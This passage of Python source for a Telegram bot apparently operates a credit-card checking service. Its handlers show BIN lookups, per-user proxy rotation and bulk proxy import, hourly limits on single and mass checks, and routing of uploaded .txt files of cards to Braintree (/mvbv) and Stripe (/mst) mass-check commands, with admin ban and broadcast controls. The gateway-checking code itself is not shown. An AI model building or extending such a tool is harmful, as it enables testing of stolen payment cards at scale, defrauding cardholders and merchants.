        f"➤ {_b('Level')} ⌇ {info['level']}\n"
        f"➤ {_b('Bank')} ⌇ {info['bank']}\n"
        f"➤ {_b('Country')} ⌇ {info['country']} {info['emoji']}\n"
        f"➤ {_b('Currency')} ⌇ {info['currency']}\n"
        f"➤ {_b('Prepaid')} ⌇ {'Yes' if info['prepaid'] else 'No'}"
    )
    await msg.reply(text, parse_mode=ParseMode.HTML)

@dp.message(F.text, F.text.regexp(r"^[/.]proxy(\s|$)"))
async def cmd_proxy(msg: Message):
    if not await _guard(msg):
        return
    uid = msg.from_user.id
    parts = (msg.text or "").split(maxsplit=1)
    if len(parts) < 2:
        await msg.reply(
            "Proxy Configuration\n\nPlease enter your proxy details in one of the following formats:\n\n<code>host:port</code>\n\n<code>host:port:user:pass</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    raw = parts[1].strip()
    p = px.parse_proxy(raw)
    if not p:
        await msg.reply("❌ Invalid format. Use <code>host:port</code> or <code>host:port:user:pass</code>", parse_mode=ParseMode.HTML)
        return
    if any(x["raw"] == p["raw"] for x in px.get_proxies(uid)):
        await msg.reply("⚠️ This proxy is already saved in your configuration.")
        return
    status_msg = await msg.reply(f"Testing Proxy... Please wait!\n\nProxy: <code>{px.mask_proxy(p)}</code>", parse_mode=ParseMode.HTML)
    for f in ("□■■", "■■□", "■■■"):
        try:
            await status_msg.edit_text(f"Testing Proxy... Please wait!\n\n{f}\n\nProxy: <code>{px.mask_proxy(p)}</code>", parse_mode=ParseMode.HTML)
        except Exception:
            pass
        await asyncio.sleep(0.4)
    res = await px.test_proxy(p)
    if res["ok"]:
        px.add_proxy(uid, p)
        await status_msg.edit_text(
            "━━━━━━━━━━━━━━━━━━\n"
            "✅ PROXY CHECK PASSED!\n\n"
            "The proxy authorization was successful and the proxy has been saved to your configuration.\n\n"
            f"IP: <code>{res['ip']}</code>\n"
            f"Ping: <code>{res['ping']:.0f} ms</code>\n"
            f"Country: <code>{res['country']}</code>\n"
            f"Proxy: <code>{px.mask_proxy(p)}</code>\n\n"
            "━━━━━━━━━━━━━━━━━━",
            parse_mode=ParseMode.HTML,
        )
    else:
        await status_msg.edit_text(
            "━━━━━━━━━━━━━━━━━━\n"
            "❌ PROXY CHECK FAILED!\n\n"
            "The proxy authorization failed and it cannot be saved to your configuration because of the following error:\n\n"
            f"—> {res['error']}\n\n"
            "━━━━━━━━━━━━━━━━━━",
            parse_mode=ParseMode.HTML,
        )

@dp.message(F.text, F.text.regexp(r"^[/.]proxyfile(\s|$)"))
async def cmd_proxyfile(msg: Message):
    if not await _guard(msg):
        return
    uid = msg.from_user.id
    doc = None
    if msg.reply_to_message and msg.reply_to_message.document:
        doc = msg.reply_to_message.document
    if not doc or not (doc.file_name or "").lower().endswith(".txt"):
        await msg.reply("Reply to a <code>.txt</code> file with proxies (one per line).", parse_mode=ParseMode.HTML)
        return
    file = await msg.bot.get_file(doc.file_id)
    buf = await msg.bot.download_file(file.file_path)
    lines = [l.strip() for l in buf.decode("utf-8", errors="ignore").splitlines() if l.strip()]
    if not lines:
        await msg.reply("❌ File is empty.")
        return
    proc = await msg.reply(f"Testing {len(lines)} proxies...")
    added = 0
    failed = 0
    for i, line in enumerate(lines, 1):
        p = px.parse_proxy(line)
        if not p:
            failed += 1
            continue
        if any(x["raw"] == p["raw"] for x in px.get_proxies(uid)):
            failed += 1
            continue
        res = await px.test_proxy(p)
        if res["ok"]:
            px.add_proxy(uid, p)
            added += 1
        else:
            failed += 1
        await proc.edit_text(f"Testing proxies... {i}/{len(lines)}\n✅ {added}  ❌ {failed}")
    await proc.edit_text(f"✅ Done. Added: {added}, Failed: {failed}")

@dp.message(Command("myproxy"))
async def cmd_myproxy(msg: Message):
    if not await _guard(msg):
        return
    uid = msg.from_user.id
    lst = px.get_proxies(uid)
    if not lst:
        await msg.reply("❌ No proxies saved. Use /proxy to add one.")
        return
    content = "\n".join(p["raw"] for p in lst)
    await msg.reply_document(
        BufferedInputFile(content.encode(), filename=f"myproxies_{uid}.txt"),
        caption=f"📦 Your proxies: {len(lst)}",
    )

@dp.message(F.text, F.text.regexp(r"^[/.]remove(\s|$)"))
async def cmd_remove(msg: Message):
    if not await _guard(msg):
        return
    uid = msg.from_user.id
    parts = (msg.text or "").split(maxsplit=1)
    if len(parts) < 2:
        await msg.reply("Usage: <code>/remove host:port</code>", parse_mode=ParseMode.HTML)
        return
    raw = parts[1].strip()
    if px.remove_proxy(uid, raw):
        await msg.reply("✅ Proxy Removed Successfully!\n\nYour saved proxy has been removed from your configuration.")
    else:
        await msg.reply("❌ Proxy not found in your configuration.")

@dp.message(Command("remall"))
async def cmd_remall(msg: Message):
    if not await _guard(msg):
        return
    uid = msg.from_user.id
    n = px.remove_all(uid)
    await msg.reply(f"✅ Removed all saved proxies. ({n} removed)")

@dp.message(Command("myinfo"))
async def cmd_myinfo(msg: Message):
    if not await _guard(msg):
        return
    u = msg.from_user
    uid = u.id
    admin = storage.is_admin(uid, ADMIN_ID)
    s = storage.STATS[uid]
    text = (
        f"『 𝑼𝑺𝑬𝑹 𝑰𝑵𝑭𝑶 』 👤\n\n"
        f"➤ {_b('Name')} ⌇ {u.first_name or '-'}\n"
        f"➤ {_b('ID')} ⌇ <code>{uid}</code>\n"
        f"➤ {_b('Username')} ⌇ @{u.username or '-'}\n"
        f"➤ {_b('Role')} ⌇ {'Admin' if admin else 'User'}\n"
        f"➤ {_b('Banned')} ⌇ {'Yes' if storage.is_banned(uid) else 'No'}\n"
        f"➤ {_b('Proxies')} ⌇ {len(px.get_proxies(uid))}\n"
        f"➤ {_b('Checked')} ⌇ {s['checked']}"
    )
    await msg.reply(text, parse_mode=ParseMode.HTML)

@dp.message(Command("stats"))
async def cmd_stats(msg: Message):
    if not await _guard(msg):
        return
    uid = msg.from_user.id
    s = storage.STATS[uid]
    now = time.time()
    single_h = sum(1 for t in s["single"] if now - t < 3600)
    mass_h = sum(1 for t in s["mass"] if now - t < 3600)
    admin = storage.is_admin(uid, ADMIN_ID)
    text = (
        f"『 𝑺𝑻𝑨𝑻𝑺 』 📊\n\n"
        f"➤ {_b('Single / hour')} ⌇ {single_h}/{SINGLE_HOURLY_LIMIT + storage.EXTRA_LIMIT[uid]}\n"
        f"➤ {_b('Mass / hour')} ⌇ {mass_h}/{MASS_HOURLY_LIMIT + storage.EXTRA_LIMIT[uid]}\n"
        f"➤ {_b('Total checked')} ⌇ {s['checked']}\n"
        f"➤ {_b('Extra limit')} ⌇ {storage.EXTRA_LIMIT[uid]}\n"
        f"➤ {_b('Admin')} ⌇ {'Yes (no limit)' if admin else 'No'}"
    )
    await msg.reply(text, parse_mode=ParseMode.HTML)

@dp.message(F.text, F.text.regexp(r"^[/.]ban(\s|$)"))
async def cmd_ban(msg: Message):
    if not storage.is_admin(msg.from_user.id, ADMIN_ID):
        await msg.reply("❌ Unauthorized."); return
    parts = (msg.text or "").split()
    if len(parts) < 2 or not parts[1].isdigit():
        await msg.reply("Usage: <code>/ban userid</code>", parse_mode=ParseMode.HTML); return
    storage.ban_user(int(parts[1]))
    await msg.reply(f"✅ User <code>{parts[1]}</code> banned.", parse_mode=ParseMode.HTML)

@dp.message(F.text, F.text.regexp(r"^[/.]unban(\s|$)"))
async def cmd_unban(msg: Message):
    if not storage.is_admin(msg.from_user.id, ADMIN_ID):
        await msg.reply("❌ Unauthorized."); return
    parts = (msg.text or "").split()
    if len(parts) < 2 or not parts[1].isdigit():
        await msg.reply("Usage: <code>/unban userid</code>", parse_mode=ParseMode.HTML); return
    storage.unban_user(int(parts[1]))
    await msg.reply(f"✅ User <code>{parts[1]}</code> unbanned.", parse_mode=ParseMode.HTML)

@dp.message(F.text, F.text.regexp(r"^[/.]reset(\s|$)"))
async def cmd_reset(msg: Message):
    if not storage.is_admin(msg.from_user.id, ADMIN_ID):
        await msg.reply("❌ Unauthorized."); return
    parts = (msg.text or "").split()
    if len(parts) < 2 or not parts[1].isdigit():
        await msg.reply("Usage: <code>/reset userid</code>", parse_mode=ParseMode.HTML); return
    storage.reset_user(int(parts[1]))
    await msg.reply(f"✅ User <code>{parts[1]}</code> limits reset.", parse_mode=ParseMode.HTML)

@dp.message(F.text, F.text.regexp(r"^[/.]increase(\s|$)"))
async def cmd_increase(msg: Message):
    if not storage.is_admin(msg.from_user.id, ADMIN_ID):
        await msg.reply("❌ Unauthorized."); return
    parts = (msg.text or "").split()
    if len(parts) < 3 or not parts[1].isdigit() or not parts[2].lstrip("-").isdigit():
        await msg.reply("Usage: <code>/increase userid number</code>", parse_mode=ParseMode.HTML); return
    storage.increase_limit(int(parts[1]), int(parts[2]))
    await msg.reply(f"✅ User <code>{parts[1]}</code> limit increased by {parts[2]}.", parse_mode=ParseMode.HTML)

@dp.message(Command("adminlist"))
async def cmd_adminlist(msg: Message):
    if not storage.is_admin(msg.from_user.id, ADMIN_ID):
        await msg.reply("❌ Unauthorized."); return
    banned = [u for u, d in storage.BANS.items() if d.get("banned")]
    await msg.reply(
        f"『 𝑨𝑫𝑴𝑰𝑵 𝑳𝑰𝑺𝑻 』\n\n➤ Admin ID: <code>{ADMIN_ID}</code>\n➤ Banned users: <code>{len(banned)}</code>",
        parse_mode=ParseMode.HTML,
    )

@dp.message(Command("broadcast"))
async def cmd_broadcast(msg: Message):
    if not storage.is_admin(msg.from_user.id, ADMIN_ID):
        await msg.reply("❌ Unauthorized."); return
    parts = (msg.text or "").split(maxsplit=1)
    if len(parts) < 2:
        await msg.reply("Usage: <code>/broadcast message</code>", parse_mode=ParseMode.HTML); return
    text = parts[1]
    sent = failed = 0
    for uid in list(storage.STATS.keys()):
        try:
            await msg.bot.send_message(uid, text); sent += 1
        except Exception:
            failed += 1
    await msg.reply(f"✅ Broadcast done. Sent: {sent}, Failed: {failed}")

@dp.message(Command("proxyall"))
async def cmd_proxyall(msg: Message):
    if not storage.is_admin(msg.from_user.id, ADMIN_ID):
        await msg.reply("❌ Unauthorized."); return
    lines = []
    for uid, lst in storage.PROXIES.items():
        if not lst: continue
        lines.append(f"# User {uid}")
        for p in lst:
            lines.append(p["raw"])
    if not lines:
        await msg.reply("No proxies saved by any user."); return
    content = "\n".join(lines)
    await msg.reply_document(
        BufferedInputFile(content.encode(), filename="all_proxies.txt"),
        caption=f"📦 Total proxies: {sum(len(v) for v in storage.PROXIES.values())}",
    )

@dp.message(F.document)
async def on_document(msg: Message):
    if not await _guard(msg):
        return
    name = (msg.document.file_name or "").lower()
    caption = (msg.caption or "").strip()
    if not name.endswith(".txt"):
        await msg.reply("❌ Unsupported file. Send cards as text or reply a .txt with /mvbv or /mst.")
        return
    if caption.startswith("/mvbv") or caption.startswith(".mvbv"):
        await cmd_mvbv(msg, file_reply=msg)
        return
    if caption.startswith("/mst") or caption.startswith(".mst"):
        await cmd_mst(msg, file_reply=msg)
        return
    if caption.startswith("/proxyfile") or caption.startswith(".proxyfile"):
        await cmd_proxyfile(msg)
        return
    await msg.reply(
        "📎 Reply this file with <code>/mvbv</code> (Braintree) or <code>/mst</code> (Stripe) to mass check, or <code>/proxyfile</code> to import proxies.",
        parse_mode=ParseMode.HTML,
    )

async def main():
    bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
